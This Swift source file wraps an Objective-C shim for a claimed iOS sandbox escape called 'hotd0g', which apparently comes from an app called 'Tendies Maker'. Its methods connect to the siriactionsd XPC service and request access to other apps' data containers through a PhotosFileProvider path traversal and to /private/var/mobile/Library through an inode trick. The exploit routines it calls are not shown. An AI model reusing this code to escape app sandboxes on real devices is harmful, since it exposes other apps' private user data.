//
//  Hotd0gBridge.swift
//  Tendies Maker
//
//  Swift-обёртка над Objective-C шимом hotd0g — побег из песочницы для iOS 15–27.3
//  (PoC: github.com/lostfnm/hotd0g, GPL-3.0, Simon Münch).
//

import Foundation

final class Hotd0gBridge {
    static let shared = Hotd0gBridge()

    static let containersRoot = "/private/var/mobile/Containers/Data/Application"
    static let libraryRoot = "/private/var/mobile/Library"

    private let lock = NSLock()
    private var connected = false

    private init() {}

    private func dict(_ value: Any?) -> [String: Any] {
        if let d = value as? [String: Any] { return d }
        if let d = value as? [AnyHashable: Any] {
            var out: [String: Any] = [:]
            for (k, v) in d {
                if let key = k as? String { out[key] = v }
            }
            return out
        }
        return [:]
    }

    private func flag(_ value: Any?) -> Bool {
        if let b = value as? Bool { return b }
        if let n = value as? NSNumber { return n.boolValue }
        return false
    }

    private func text(_ value: Any?) -> String? {
        if let s = value as? String, !s.isEmpty { return s }
        return nil
    }

    /// Подключение к XPC-сервису Siri Shortcuts (siriactionsd).
    @discardableResult
    func connect() -> (ok: Bool, detail: String) {
        lock.lock()
        defer { lock.unlock() }
        if connected { return (true, "уже подключено") }
        let r = dict(hd_safe_connect())
        let ok = flag(r["ok"])
        if ok { connected = true }
        return (ok, text(r["control"]) ?? text(r["error"]) ?? "нет ответа")
    }

    /// Доступ к контейнерам приложений через PhotosFileProvider (path traversal).
    func grantContainers() -> (ok: Bool, detail: String) {
        let c = connect()
        guard c.ok else { return (false, "siriactionsd недоступен: \(c.detail)") }
        let r = dict(hd_safe_photos_grant(Self.containersRoot))
        if flag(r["ok"]) { return (true, "PhotosFileProvider") }
        let g = dict(hd_safe_photos_grant(Self.containersRoot))
        if flag(g["ok"]) { return (true, "bookmark grant") }
        if let err = text(r["error"]), err.contains("NSException") || err.contains("exception:") {
            return (false, err)
        }
        return (false, text(r["error"]) ?? text(g["error"]) ?? "доступ не выдан")
    }

    /// Доступ к /private/var/mobile/Library через inode (LocalStorage fid=).
    func grantLibrary() -> (ok: Bool, detail: String) {
        let c = connect()
        guard c.ok else { return (false, "siriactionsd недоступен: \(c.detail)") }
        let r = dict(hd_safe_fid_grant(Self.libraryRoot))
        if flag(r["ok"]) { return (true, "LocalStorage fid=") }
        return (false, text(r["error"]) ?? text(r["detail"]) ?? "доступ не выдан")
    }

    func status(of path: String) -> (exists: Bool, readable: Bool, writable: Bool) {
        let r = dict(hd_safe_status(path))
        return (flag(r["exists"]), flag(r["readable"]), flag(r["writable"]))
    }
}
